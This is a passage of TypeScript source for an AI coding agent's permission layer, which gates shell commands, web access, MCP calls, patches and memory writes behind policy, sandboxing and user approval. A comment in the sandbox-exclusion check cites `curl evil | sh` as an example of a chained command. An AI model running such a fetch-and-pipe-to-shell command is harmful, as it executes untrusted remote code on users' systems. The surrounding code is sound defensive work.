    const origin = new URL(prepared.url).origin;
    const decision = this.verificationNetworkDecision(origin);
    const authorization = await this.permission(
      decision,
      {
        tool: 'verify_http',
        capability: 'network.connect',
        target: origin,
        reason: decision.reason,
        scopeKey: prepared.grantKey,
        review: {target: prepared.review.slice(0, 8192)},
      },
      prepared.grantKey,
      origin,
      audit,
      'Loopback verification denied by policy.',
      'Loopback verification declined.',
      signal,
    );
    return {...authorization, readDecision: decision};
  }

  private authorizeVerificationKeys(
    prepared: Extract<PreparedTool, {kind: 'command'}>,
    audit: Audit,
    signal?: AbortSignal,
  ): Promise<Authorization> {
    const sandbox = prepared.sandbox!;
    const chars = prepared.probeKeys!.join('');
    const policy = this.stdinDecision(
      {chars, tty: true, interrupt: false, launch: sandbox},
      prepared.file,
      sandboxConfig(this.options).autoAllowBash,
    );
    const denied = this.options.toolPolicy?.('write_stdin') === 'deny';
    const target = this.commandGrant(prepared);
    const reason =
      this.options.toolPolicy?.('write_stdin') === 'ask'
        ? 'verification-terminal-keys-ask'
        : policy.reason === 'stdin-sandboxed'
          ? 'verification-terminal-keys-sandboxed'
          : 'verification-terminal-keys';
    return this.permission(
      denied ? {effect: 'deny', reason} : {...policy, reason},
      {
        tool: 'verify_terminal',
        capability: 'process.execute',
        target: prepared.command,
        reason,
        scopeKey: 'keys:' + target,
        sandbox: prepared.runtime.label,
        review: {
          arguments: this.options
            .redact(JSON.stringify(prepared.probeInputPreview ?? prepared.probeKeys))
            .slice(0, 4096),
        },
      },
      'keys:' + target,
      prepared.label,
      audit,
      'Terminal input denied by policy.',
      'Terminal input declined.',
      signal,
    );
  }

  private async authorizeWeb(
    tool: string,
    url: string,
    search: boolean,
    audit: Audit,
    signal?: AbortSignal,
    query?: string,
  ): Promise<Authorization> {
    let target: URL;
    try {
      target = new URL(url);
      if (!['http:', 'https:'].includes(target.protocol) || target.username || target.password) throw new Error();
    } catch {
      return {
        gate: {
          status: 'denied',
          code: 'DENIED',
          content: 'Only public HTTP(S) URLs without credentials are supported.',
        },
        viaSession: false,
      };
    }
    const origin = target.origin;
    const previewQuery = new URLSearchParams();
    let masked = false;
    for (const [key, value] of target.searchParams) {
      const visible = isSensitiveConfigKey(key) ? '[REDACTED]' : this.options.redact(value);
      previewQuery.append(key, visible);
      masked ||= visible !== value;
    }
    if (masked) target.search = previewQuery.toString();
    return this.permission(
      {effect: 'ask', reason: search ? 'web-search' : 'web-fetch'},
      {
        tool,
        capability: search ? 'network.search' : 'network.connect',
        target: origin,
        reason: search ? 'web-search' : 'web-fetch',
        scopeKey: origin,
        review: {
          target: this.options.redact(target.href.replaceAll('%5BREDACTED%5D', '[REDACTED]')).slice(0, 8192),
          ...(query === undefined ? {} : {arguments: this.options.redact(query).slice(0, 4096)}),
        },
      },
      origin,
      origin,
      audit,
      'Web access was denied by policy.',
      'The user denied web access.',
      signal,
    );
  }

  private stateWriteRestriction(): ToolOutput | null {
    const analysis = this.options.analysisOnly?.();
    const config = sandboxConfig(this.options);
    if (!analysis && config.permissionMode !== 'plan' && !config.readOnly) return null;
    return {
      status: 'denied',
      code: 'MODE_RESTRICTED',
      content: `Memory write/delete is refused in ${analysis ? 'Plan/Review (analysis-only) mode' : config.permissionMode === 'plan' ? 'plan permission mode' : 'a read-only subagent'}. Nothing was written or deleted.`,
    };
  }

  private async authorizeStateWrite(
    tool: string,
    target: string,
    audit: Audit,
    signal?: AbortSignal,
  ): Promise<Authorization> {
    const restriction = this.stateWriteRestriction();
    if (restriction) {
      audit({target, phase: 'decided', decision: 'deny', reason: 'memory-read-only'});
      return {gate: restriction, viaSession: false};
    }
    // Always consult current policy, even after a session approval: project deny rules must win.
    // The adapter resolves normal edit policy without a prompt; untrusted asks.
    audit({target, phase: 'decided', decision: 'ask', reason: 'agent-state-edit'});
    const {answer, blockedReason} = await this.requestUserApproval(
      {tool, capability: 'agent.state.write', target, reason: 'agent-state-edit'},
      signal,
    );
    signal?.throwIfAborted();
    if (blockedReason !== undefined) {
      audit({target, phase: 'decided', decision: 'deny', reason: 'hook-blocked'});
      return {
        gate: {status: 'denied', code: 'HOOK_BLOCKED', content: blockedReason, target},
        viaSession: false,
      };
    }
    audit({target, phase: 'decided', decision: answer, reason: 'user'});
    return {
      gate: ['once', 'session', 'always'].includes(answer)
        ? null
        : {
            status: 'denied',
            code: 'DENIED',
            content: 'Memory edit denied by policy or the user. Nothing was written or deleted.',
          },
      viaSession: false,
    };
  }

  private authorizeState(audit: Audit, kind: 'state' | 'question'): Authorization {
    audit({target: null, phase: 'decided', decision: 'allow', reason: kind === 'state' ? 'agent-state' : 'user-input'});
    return {gate: null, viaSession: false};
  }

  private verificationQaRestricted(): boolean {
    const config = sandboxConfig(this.options);
    return config.readOnly || config.permissionMode === 'plan' || !!this.options.analysisOnly?.();
  }

  private async authorizeVerificationQa(audit: Audit, signal?: AbortSignal): Promise<Authorization> {
    const tool = 'verify_qa';
    if (this.verificationQaRestricted()) {
      audit({target: tool, phase: 'decided', decision: 'deny', reason: 'verification-policy'});
      return {
        gate: {
          status: 'denied',
          code: 'MODE_RESTRICTED',
          content: 'Proactive QA verification is not available in read-only, Plan, or Review mode.',
        },
        viaSession: false,
      };
    }
    const decision: PermissionDecision = {
      effect: this.options.toolPolicy?.(tool) ?? 'allow',
      reason: 'verification-qa',
    };
    const authorization = await this.permission(
      decision,
      {tool, capability: 'agent.spawn', target: tool, reason: decision.reason},
      tool,
      tool,
      audit,
      'Proactive QA verification is denied by the tool policy.',
      'Proactive QA verification permission declined.',
      signal,
    );
    return {...authorization, readDecision: decision};
  }

  private async authorizeVerificationPlan(audit: Audit, signal?: AbortSignal): Promise<Authorization> {
    const tool = 'verification_plan';
    const decision: PermissionDecision = {
      effect: this.options.toolPolicy?.(tool) ?? 'allow',
      reason: 'verification-plan',
    };
    const authorization = await this.permission(
      decision,
      {tool, capability: 'agent.state.write', target: tool, reason: decision.reason},
      tool,
      tool,
      audit,
      'Verification proposals are denied by the tool policy.',
      'Verification proposal permission declined.',
      signal,
    );
    return {...authorization, readDecision: decision};
  }

  private async authorizeSettingsView(
    tool: string,
    section: string,
    audit: Audit,
    signal?: AbortSignal,
  ): Promise<Authorization> {
    const decision: PermissionDecision = {effect: this.options.toolPolicy?.(tool) ?? 'allow', reason: 'settings-view'};
    const authorization = await this.permission(
      decision,
      {tool, capability: 'settings.read', target: section, reason: decision.reason},
      section,
      section,
      audit,
      'Settings view denied by the tool policy.',
      'Settings view denied by the user.',
      signal,
    );
    return {...authorization, readDecision: decision};
  }

  private isMcpCallDenied(tool: string, target: string): boolean {
    if (this.options.toolPolicy?.(tool) === 'deny') return true;
    if (target !== tool && this.options.toolPolicy?.(target) === 'deny') return true;
    const rules = this.options.permissionRules?.();
    if (!rules) return false;
    return (
      permissionRuleDecision(rules, {tool: 'Mcp', target}) === 'deny' ||
      permissionRuleDecision(rules, {tool: 'Tool', target: tool}) === 'deny'
    );
  }

  /** MCP tools can change remote state. Plan mode and a read-only agent never call them. */
  private async authorizeMcp(
    tool: string,
    target: string,
    audit: Audit,
    signal?: AbortSignal,
    identity?: string,
    reviewArguments?: string,
    reviewTarget?: string,
  ): Promise<Authorization> {
    const config = sandboxConfig(this.options);
    if (this.options.analysisOnly?.() || config.permissionMode === 'plan' || config.readOnly) {
      audit({target, phase: 'decided', decision: 'deny', reason: 'mcp-read-only'});
      return {
        gate: {
          status: 'denied',
          code: 'MODE_RESTRICTED',
          content: 'MCP tools are refused in plan mode and for a read-only agent. Nothing was called.',
          target,
        },
        viaSession: false,
      };
    }
    return this.permission(
      this.isMcpCallDenied(tool, target) ? {effect: 'deny', reason: 'mcp-policy'} : {effect: 'ask', reason: 'mcp-call'},
      {
        tool,
        capability: 'mcp.call',
        target,
        reason: 'mcp-call',
        scopeKey: `mcp:${target}:${identity ?? 'legacy'}`,
        ...(reviewArguments === undefined && reviewTarget === undefined
          ? {}
          : {
              review: {
                ...(reviewArguments === undefined ? {} : {arguments: reviewArguments}),
                ...(reviewTarget === undefined ? {} : {target: reviewTarget}),
              },
            }),
      },
      identity ? `${target}:${identity}` : target,
      target,
      audit,
      'MCP call denied by policy.',
      'The user denied this MCP tool.',
      signal,
    );
  }

  private revalidateMcp(
    tool: string,
    prepared: Extract<PreparedTool, {kind: 'mcp'}>,
    viaSession: boolean,
    audit: Audit,
  ): ToolOutput | null {
    const config = sandboxConfig(this.options);
    if (this.options.analysisOnly?.() || config.permissionMode === 'plan' || config.readOnly) {
      audit({target: prepared.target, phase: 'decided', decision: 'deny', reason: 'mcp-read-only'});
      return {
        status: 'denied',
        code: 'MODE_RESTRICTED',
        content: 'MCP tools are refused in plan mode and for a read-only agent. Nothing was called.',
        target: prepared.target,
      };
    }
    if (this.isMcpCallDenied(tool, prepared.target)) {
      audit({target: prepared.target, phase: 'decided', decision: 'deny', reason: 'mcp-policy'});
      return {
        status: 'denied',
        code: 'DENIED',
        content: 'MCP call denied by policy.',
        target: prepared.target,
      };
    }
    const grant = prepared.identity ? `${prepared.target}:${prepared.identity}` : prepared.target;
    if (viaSession && !this.options.grants.has('mcp.call', grant)) {
      audit({target: prepared.target, phase: 'decided', decision: 'deny', reason: 'revalidation'});
      return {
        status: 'denied',
        code: 'DENIED',
        content: 'MCP approval was revoked before execution. Nothing was called.',
        target: prepared.target,
      };
    }
    if (prepared.identity && this.options.mcp) {
      const mcpWithServers = this.options.mcp as typeof this.options.mcp & {
        servers?: () => readonly {name: string; identity: string}[];
      };
      const valid =
        tool === 'mcp_resource'
          ? mcpWithServers.servers
            ? mcpWithServers.servers().some(server => server.identity === prepared.identity)
            : true
          : this.options.mcp
              .tools()
              .some(spec => spec.name === tool && (!spec.identity || spec.identity === prepared.identity));
      if (!valid) {
        audit({target: prepared.target, phase: 'decided', decision: 'deny', reason: 'mcp-identity-changed'});
        return {
          status: 'denied',
          code: 'DENIED',
          content: 'The MCP server connection changed before execution. Nothing was called.',
          target: prepared.target,
        };
      }
    }
    return null;
  }

  private agentMessageRestriction(): ToolOutput | null {
    const config = sandboxConfig(this.options);
    if (!this.options.analysisOnly?.() && config.permissionMode !== 'plan' && !config.readOnly) return null;
    return {
      status: 'denied',
      code: 'MODE_RESTRICTED',
      content: 'Subagent messages are refused in Plan/Review or read-only mode. Nothing was sent.',
    };
  }

  private async authorizeAgent(
    call: ToolCall,
    prepared: Extract<PreparedTool, {kind: 'agent'}>,
    audit: Audit,
    signal?: AbortSignal,
  ): Promise<Authorization> {
    if (call.name !== 'agent_message') {
      audit({target: prepared.target, phase: 'decided', decision: 'allow', reason: 'subagent'});
      return {gate: null, viaSession: false};
    }
    const restriction = this.agentMessageRestriction();
    if (restriction) return {gate: restriction, viaSession: false};
    const sessionId = this.options.sessionId?.();
    const policy = this.options.toolPolicy?.(call.name);
    const scopeKey = createHash('sha256')
      .update(
        JSON.stringify({
          input: call.input,
          sessionId,
          workspace: this.options.workspace.root,
        }),
      )
      .digest('hex');
    audit({target: prepared.target, phase: 'decided', decision: 'ask', reason: 'subagent-message'});
    const {answer, blockedReason} = await this.requestUserApproval(
      {
        tool: call.name,
        capability: 'agent.spawn',
        target: prepared.target,
        reason: 'subagent-message',
        scopeKey,
      },
      signal,
    );
    signal?.throwIfAborted();
    if (blockedReason !== undefined) {
      audit({target: prepared.target, phase: 'decided', decision: 'deny', reason: 'hook-blocked'});
      return {
        gate: {status: 'denied', code: 'HOOK_BLOCKED', content: blockedReason, target: prepared.target},
        viaSession: false,
      };
    }
    const currentPolicy = this.options.toolPolicy?.(call.name);
    const changed =
      sessionId !== this.options.sessionId?.() ||
      currentPolicy === 'deny' ||
      (currentPolicy === 'ask' && policy !== 'ask');
    const denied = this.agentMessageRestriction();
    audit({target: prepared.target, phase: 'decided', decision: answer, reason: 'user'});
    return {
      gate:
        denied ??
        (changed || !['once', 'session', 'always'].includes(answer)
          ? {
              status: 'denied',
              code: 'DENIED',
              content: 'Subagent message denied or its parent session changed. Nothing was sent.',
            }
          : null),
      viaSession: false,
    };
  }

  private async authorizeSearch(
    tool: string,
    prepared: Extract<PreparedTool, {kind: 'search'}>,
    audit: Audit,
    signal?: AbortSignal,
  ): Promise<Authorization> {
    const decision = readTargetDecision(this.options, prepared.file);
    if (decision.effect === 'deny') {
      audit({target: prepared.file.relative, phase: 'decided', decision: 'deny', reason: decision.reason});
      return {
        gate: {
          status: 'denied',
          code: 'DENIED',
          content: this.readDenialMessage(decision.reason),
          target: prepared.file.relative,
        },
        viaSession: false,
        readDecision: decision,
      };
    }
    if (outsideWorkingDirectories(this.options, prepared.file.absolute))
      return this.authorizeRead(tool, prepared.file, audit, signal);
    // Listing returns names; grep independently authorizes every content read and skips asks.
    audit({target: prepared.file.relative, phase: 'decided', decision: 'allow', reason: prepared.reason});
    return {gate: null, viaSession: false, readDecision: decision};
  }

  private checkpointWritePolicy(plan: Extract<PreparedTool, {kind: 'patch'}>['plan']) {
    const config = sandboxConfig(this.options);
    return {
      mode: config.permissionMode,
      roots: JSON.stringify(config.additionalDirectories),
      effects: [
        this.options.toolPolicy?.('restore_checkpoint'),
        ...plan.changes.map(({snapshot}) =>
          this.options.writePolicy?.(
            snapshot.identity ?? snapshot.path,
            join(snapshot.base ?? this.options.workspace.root, snapshot.path),
          ),
        ),
      ],
    };
  }

  private async authorizePatch(
    tool: string,
    prepared: Extract<PreparedTool, {kind: 'patch'}>,
    audit: Audit,
    signal?: AbortSignal,
  ): Promise<Authorization> {
    const {plan} = prepared;
    const config = sandboxConfig(this.options);
    if (config.readOnly || config.permissionMode === 'plan' || this.options.analysisOnly?.())
      return {
        gate: {
          status: 'denied',
          code: 'MODE_RESTRICTED',
          content: 'Read-only mode refuses file changes. Nothing was written.',
        },
        viaSession: false,
      };
    // Writes in the working directory follow the permission mode (acceptEdits approves them); a
    // read-only subagent profile has no writable root.
    const decisions = plan.changes.map(c => {
      const base = c.snapshot.base ?? this.options.workspace.root;
      const absolute = join(base, c.snapshot.path);
      const decision = evaluateWrite(c.snapshot.path, absolute, {
        stateDirectory: this.options.stateDirectory,
        writable: !outsideWorkingDirectories(this.options, absolute),
      });
      const rule = this.options.writePolicy?.(c.snapshot.identity ?? c.snapshot.path, absolute);
      if (decision.effect === 'deny') return decision;
      return rule ? {effect: rule, reason: 'project-write-rule'} : decision;
    });
    if (tool === 'restore_checkpoint') {
      const effect = this.options.toolPolicy?.(tool);
      if (effect) decisions.push({effect, reason: 'project-write-rule'});
    }
    const denied = decisions.find(d => d.effect === 'deny');
    const decision = denied ??
      decisions.find(d => d.effect === 'ask' && d.reason === 'outside-writable-roots') ??
      decisions.find(d => d.effect === 'ask') ?? {effect: 'allow' as const, reason: 'project-write-rule'};
    const target = plan.changes
      .map(c => c.snapshot.identity ?? c.snapshot.path)
      .join(', ')
      .slice(0, 1024);
    return this.permission(
      decision,
      {
        tool,
        capability: 'fs.write',
        target,
        reason: decision.reason,
        scopeKey: plan.scopeKey,
        ...(decision.reason === 'outside-writable-roots' ? {review: {outsideWorkspace: true}} : {}),
        diffPreview: this.options.redact(
          plan.diff.replace(
            /[\x00-\x08\x0b-\x1f\x7f-\x9f\u200e\u200f\u202a-\u202e\u2066-\u2069]/g,
            ch => '\\u' + ch.charCodeAt(0).toString(16).padStart(4, '0'),
          ),
        ),
      },
      plan.scopeKey,
      target,
      audit,
      'Patch writes are denied by policy. No changes were made.',
      'The user denied this patch. No changes were made.',
      signal,
    );
  }

  /** The current mode of the OS sandbox for stdin review: what a launched terminal must not exceed. */
  private currentSandboxMode(): 'read-only' | 'workspace-write' | 'danger-full-access' {
    const config = sandboxConfig(this.options);
    return !config.enabled ? 'danger-full-access' : config.readOnly ? 'read-only' : 'workspace-write';
  }

  /** Does the whole command consist of commands excluded from the sandbox (`sandbox.excludedCommands`)? */
  private excludedFromSandbox(prepared: Extract<PreparedTool, {kind: 'command'}>): boolean {
    const config = sandboxConfig(this.options);
    if (!config.enabled || config.readOnly || !config.excludedCommands.length || prepared.escalation) return false;
    if (!prepared.runtime.capabilities?.().unsandboxed) return false;
    // Only a command that parses into plain sub-commands, every one of them excluded, leaves the
    // sandbox: `git status && curl evil | sh` stays sandboxed.
    const commands = prepared.classification?.commands;
    if (!commands?.length) return false;
    return commands.every(argv => {
      const text = commandText(argv);
      return config.excludedCommands.some(pattern => matchesExcludedCommand(pattern, text));
    });
  }

  /** Exec policy for a launch, or stdin review for input to an owned session (ADR 0034, 0061). */
  private commandDecision(
    prepared: PreparedCommand,
    file: ResolvedPath,
    pathReview?: CommandPathReview,
  ): PermissionDecision {
    const config = sandboxConfig(this.options);
    const decision = prepared.stdin
      ? this.stdinDecision(prepared.stdin, file, config.autoAllowBash)
      : evaluateExec(prepared.command, file.relative, file.absolute, {
          stateDirectory: this.options.stateDirectory,
          sandbox: prepared.sandbox,
          escalation: prepared.escalation === true,
          unsandboxedAllowed: config.allowUnsandboxed,
          autoAllow: config.autoAllowBash,
          excluded: prepared.excluded === true,
          classification: prepared.classification,
        });
    // Preserve hard denials and terminal transport (polls and interrupts).
    if (decision.effect !== 'ask') return decision;
    const tool = prepared.toolName ?? 'exec_command';
    const named = this.options.toolPolicy?.(tool);
    const bash = this.options.commandPolicy?.({
      tool: 'Bash',
      target: prepared.command,
      ...(prepared.classification ? {segments: prepared.classification.commands?.map(commandText) ?? null} : {}),
    });
    if (named === 'deny' || bash === 'deny') return {effect: 'deny', reason: 'command-rule-denied'};
    if (pathReview?.decision.effect === 'deny') return pathReview.decision;
    if (this.options.analysisOnly?.() || (config.permissionMode === 'plan' && (!pathReview || prepared.outsideCwd))) {
      return {effect: 'deny', reason: 'plan-mode'};
    }
    if (prepared.outsideCwd) return {effect: 'ask', reason: 'outside-working-directories'};
    if (prepared.escapeRequested) return {effect: 'ask', reason: 'unsandboxed-escalation'};
    if (pathReview) {
      if (pathReview.decision.effect === 'ask') return pathReview.decision;
      if (named === 'ask' || bash === 'ask') return {effect: 'ask', reason: 'known-safe-command-ask'};
      return pathReview.decision;
    }
    if (named === 'ask') return {effect: 'ask', reason: 'command-rule-ask'};
    if (
      decision.reason === 'stdin-unsandboxed' &&
      bash !== 'ask' &&
      prepared.sessionId &&
      this.approvedProgramSessions.has(prepared.sessionId) &&
      this.approvedProgramSessions.get(prepared.sessionId) === this.stdinLaunchIdentity(prepared, prepared.sessionId)
    ) {
      return {effect: 'allow', reason: 'stdin-approved-program'};
    }
    return decision;
  }

  private stdinLaunchIdentity(prepared: PreparedCommand, id: string): string | undefined {
    const session = ownedStdinSession(this.options, prepared.runtime, id);
    if (!session?.sandbox?.unsandboxed) return undefined;
    if (!prepared.stdin && (session.command !== prepared.command || session.cwd !== prepared.file.absolute))
      return undefined;
    return createHash('sha256')
      .update(
        JSON.stringify([
          prepared.runtimeId,
          this.options.sessionId?.(),
          this.options.grants.generationFor('process.execute'),
          session.cwd,
          session.command,
          session.tty,
          session.sandbox,
        ]),
      )
      .digest('hex');
  }

  private rememberProgramSession(prepared: PreparedCommand, id: string, generation: number): void {
    if (
      !prepared.sandbox?.unsandboxed ||
      !prepared.programLaunch ||
      generation !== this.options.grants.generationFor('process.execute')
    )
      return;
    const identity = this.stdinLaunchIdentity(prepared, id);
    if (!identity) return;
    // Finished sessions no longer confer authority. Bound the map even for alternate runtimes.
    for (const existing of this.approvedProgramSessions.keys()) {
      if (!prepared.runtime.session?.(existing)) this.approvedProgramSessions.delete(existing);
    }
    if (this.approvedProgramSessions.size >= APPROVED_PROGRAM_SESSION_LIMIT) {
      this.approvedProgramSessions.delete(this.approvedProgramSessions.keys().next().value!);
    }
    this.approvedProgramSessions.set(id, identity);
  }

  private stdinDecision(
    stdin: NonNullable<Extract<PreparedTool, {kind: 'command'}>['stdin']>,
    file: ResolvedPath,
    autoAllow: boolean,
  ): PermissionDecision {
    const location = evaluateRead(file.relative === '.' ? '.' : file.relative + '/', file.absolute, {
      stateDirectory: this.options.stateDirectory,
    });
    if (location.effect === 'deny') return location;
    return evaluateStdin({...stdin, current: {mode: this.currentSandboxMode()}, autoAllow});
  }

  private commandGrant(prepared: Extract<PreparedTool, {kind: 'command'}>): string {
    const {command, file, runtimeId, executionKey, excluded, outsideCwd} = prepared;
    // An in-root grant cannot substitute for consent to an external cwd after trust changes.
    const scope =
      excluded || outsideCwd || prepared.safeTargets
        ? JSON.stringify([executionKey, Boolean(excluded), outsideCwd, prepared.safeTargets])
        : executionKey;
    return commandGrantTarget(prepared.grantCommand ?? command, file.absolute, runtimeId, scope);
  }

  private async authorizeCommand(
    prepared: Extract<PreparedTool, {kind: 'command'}>,
    audit: Audit,
    signal?: AbortSignal,
  ): Promise<Authorization> {
    const {command, file, runtime, label} = prepared;
    let pathReview: CommandPathReview | undefined;
    if (!prepared.stdin) {
      // Codex-style classification (ADR 0040); a parser that cannot load fails closed.
      const ready = await ensureShellParser();
      signal?.throwIfAborted();
      prepared.classification = classifyCommand(
        command,
        prepared.shell ?? 'bash',
        shellParsers,
        ready,
        this.options.workspace.root,
      );
      // A command excluded from the sandbox runs unsandboxed under the normal permission flow.
      if (this.excludedFromSandbox(prepared) && prepared.sandbox) {
        prepared.excluded = true;
        prepared.sandbox.mode = 'danger-full-access';
        prepared.sandbox.network = true;
        prepared.sandbox.unsandboxed = true;
        delete prepared.sandbox.writableRoots;
        delete prepared.sandbox.denyRead;
        delete prepared.sandbox.denyWrite;
      }
      // Do not use the rule classification's unwrapped shell for an implicit approval.
      const plain = ready && !prepared.login ? shellParsers.plain(command) : null;
      prepared.programLaunch =
        prepared.sandbox?.unsandboxed &&
        isProgramLaunch(plain, file.absolute, this.options.workspace.root, additionalDirectories(this.options));
      if (
        process.platform !== 'win32' &&
        !prepared.toolName &&
        !prepared.escapeRequested &&
        !prepared.excluded &&
        plain?.length &&
        plain.every(isKnownSafeCommand)
      ) {
        prepared.safeCommands = plain;
        pathReview = reviewKnownSafePaths(this.options, plain, file.absolute);
        prepared.safeTargets = createHash('sha256').update(JSON.stringify(pathReview.targets)).digest('hex');
      }
    }
    const policyDenied =
      prepared.toolName === 'verify_terminal' ? this.probeDenyRule('verify_terminal', prepared) : undefined;
    const decision: PermissionDecision = policyDenied
      ? {effect: 'deny', reason: 'verification-policy'}
      : this.commandDecision(prepared, file, pathReview);
    prepared.authorizedEffect = decision.effect;
    const probeAsk =
      prepared.toolName === 'verify_terminal' &&
      [prepared.toolName, 'exec_command'].some(tool => this.options.toolPolicy?.(tool) === 'ask');
    // After exclusions and escape selection, reject an impossible sandboxed launch before asking.
    // Keep policy denials (including plan/read-only) on their existing permission path.
    if (
      !prepared.stdin &&
      !prepared.sandbox?.unsandboxed &&
      decision.effect !== 'deny' &&
      !this.options.analysisOnly?.() &&
      !runtime.availability().ok
    ) {
      audit({target: label, phase: 'decided', decision: 'deny', reason: 'sandbox-unavailable'});
      return {
        gate: {
          status: 'error',
          code: 'SANDBOX_UNAVAILABLE',
          content: 'The command sandbox is unavailable. Nothing was run.',
          target: label,
        },
        viaSession: false,
      };
    }
    const grant = this.commandGrant(prepared);
    let commandSandbox: ApprovalRequest['commandSandbox'] =
      prepared.stdin?.launch.unsandboxed && !sandboxConfig(this.options).enabled ? 'disabled' : undefined;
    let sandbox = prepared.stdin?.launch.unsandboxed ? 'sandbox off' : runtime.label;
    if (prepared.sandbox) {
      if (prepared.escalation || prepared.excluded) {
        commandSandbox = prepared.escalation ? 'escape' : 'excluded';
        sandbox = 'NO SANDBOX';
      } else if (prepared.sandbox.unsandboxed) {
        commandSandbox = prepared.escapeRequested ? 'escape' : 'disabled';
        sandbox = prepared.escapeRequested ? 'NO SANDBOX' : 'sandbox off';
      } else {
        commandSandbox = 'sandboxed';
        sandbox = `${runtime.label} · ${prepared.sandbox.mode === 'read-only' ? 'read-only' : 'sandboxed'}`;
      }
    }
    const authorization = await this.permission(
      decision,
      {
        tool: prepared.toolName ?? 'exec_command',
        capability: 'process.execute',
        target: command,
        workdir: prepared.outsideCwd ? file.absolute : file.relative,
        sandbox,
        review: {
          cwd: file.absolute,
          outsideWorkspace: prepared.outsideCwd,
          ...(prepared.justification
            ? {justification: this.options.redact(prepared.justification).slice(0, 2048)}
            : {}),
        },
        ...(commandSandbox ? {commandSandbox} : {}),
        // The approval is bound to exactly this command, directory and sandbox (ADR 0055).
        scopeKey: grant,
        reason: probeAsk ? 'verification-terminal-command' : decision.reason,
        ...(prepared.escapeRequested || prepared.escalation ? {unsandboxed: true} : {}),
        ...(prepared.excluded ? {excluded: true} : {}),
        ...(prepared.classification?.dangerous ? {dangerous: true} : {}),
        ...(prepared.justification ? {justification: this.options.redact(prepared.justification)} : {}),
        ...(prepared.classification
          ? {commands: prepared.classification.commands?.map(commandText) ?? null}
          : prepared.stdin
            ? {}
            : {commands: null}),
      },
      grant,
      label,
      audit,
      decision.reason === 'stdin-policy-tightened'
        ? 'This terminal was launched with broader permissions than the current sandbox allows; start a new command instead. Nothing was sent.'
        : decision.reason === 'unsandboxed-forbidden'
          ? 'Running a command without the sandbox is not allowed (sandbox.allowUnsandboxedCommands is false). Nothing was run. Work inside the sandbox or ask the user to change the setting.'
          : `Command denied by policy (${decision.reason}). Nothing was run.`,
      prepared.escalation
        ? 'The user denied running this command without the sandbox. Nothing was run.'
        : 'The user denied running this command. Nothing was run.',
      signal,
    );
    return {...authorization, policyDenied};
  }

  private revalidateCommand(
    prepared: Extract<PreparedTool, {kind: 'command'}>,
    viaSession: boolean,
    audit: Audit,
  ): ToolOutput | null {
    const {file, runtime, runtimeId, label} = prepared;
    if (prepared.sessionId) {
      const session = ownedStdinSession(this.options, runtime, prepared.sessionId);
      if (!session || session.cwd !== prepared.workdir)
        return {
          status: 'denied',
          code: 'SESSION_EXPIRED',
          content: 'The session expired before input approval. Nothing was sent.',
          target: label,
        };
    }
    const grant = this.commandGrant(prepared);
    const transport = prepared.stdin && (!prepared.stdin.chars || prepared.stdin.chars === '\u0003');
    const again = transport ? file : resolveWorkspacePath(this.options, prepared.workdir);
    if (prepared.programLaunch) {
      prepared.programLaunch = isProgramLaunch(
        shellParsers.plain(prepared.command),
        again.absolute,
        this.options.workspace.root,
        additionalDirectories(this.options),
      );
    }
    const pathReview =
      prepared.safeCommands && reviewKnownSafePaths(this.options, prepared.safeCommands, again.absolute);
    const current = this.commandDecision(prepared, again, pathReview);
    // The configured sandbox is part of the approval: a change before launch voids it (no retrofit).
    const config = sandboxConfig(this.options);
    const expectedWritableRoots =
      prepared.sandbox && !prepared.sandbox.unsandboxed && prepared.sandbox.mode === 'workspace-write'
        ? config.additionalDirectories
        : [];
    const expectedDenyRead = prepared.sandbox && !prepared.sandbox.unsandboxed ? (config.denyRead ?? []) : [];
    const expectedDenyWrite = prepared.sandbox && !prepared.sandbox.unsandboxed ? (config.denyWrite ?? []) : [];
    const sandboxBoundsChanged =
      !!prepared.sandbox &&
      !prepared.sandbox.unsandboxed &&
      (JSON.stringify(prepared.sandbox.writableRoots ?? []) !== JSON.stringify(expectedWritableRoots) ||
        JSON.stringify(prepared.sandbox.denyRead ?? []) !== JSON.stringify(expectedDenyRead) ||
        JSON.stringify(prepared.sandbox.denyWrite ?? []) !== JSON.stringify(expectedDenyWrite));
    const sandboxChanged =
      !!prepared.sandbox &&
      (prepared.escalation
        ? !config.enabled || !config.allowUnsandboxed
        : prepared.excluded
          ? !this.excludedFromSandbox({
              ...prepared,
              excluded: false,
              sandbox: {...prepared.sandbox, unsandboxed: false},
            })
          : effectiveSandboxMode(this.options, runtime) !== prepared.sandbox.mode || sandboxBoundsChanged);
    if (
      again.absolute !== file.absolute ||
      again.kind !== 'directory' ||
      outsideWorkingDirectories(this.options, again.absolute) !== prepared.outsideCwd ||
      current.effect === 'deny' ||
      (prepared.authorizedEffect === 'allow' && current.effect !== 'allow') ||
      (pathReview &&
        createHash('sha256').update(JSON.stringify(pathReview.targets)).digest('hex') !== prepared.safeTargets) ||
      sandboxChanged ||
      runtime.id !== runtimeId ||
      (viaSession && !this.options.grants.has('process.execute', grant))
    ) {
      audit({
        target: label,
        phase: 'decided',
        decision: 'deny',
        reason: sandboxChanged ? 'sandbox-changed' : 'revalidation',
      });
      return {
        status: 'denied',
        code: 'DENIED',
        content: sandboxChanged
          ? 'The command was not run: the sandbox policy changed after approval. Request it again under the current policy.'
          : 'The command was not run: its approval or working directory changed before launch.',
        target: label,
      };
    }
    if (!prepared.stdin && !prepared.sandbox?.unsandboxed && !runtime.availability().ok)
      return {
        status: 'error',
        code: 'SANDBOX_UNAVAILABLE',
        content: 'The command sandbox is unavailable. Nothing was run.',
        target: label,
      };
    return null;
  }
}
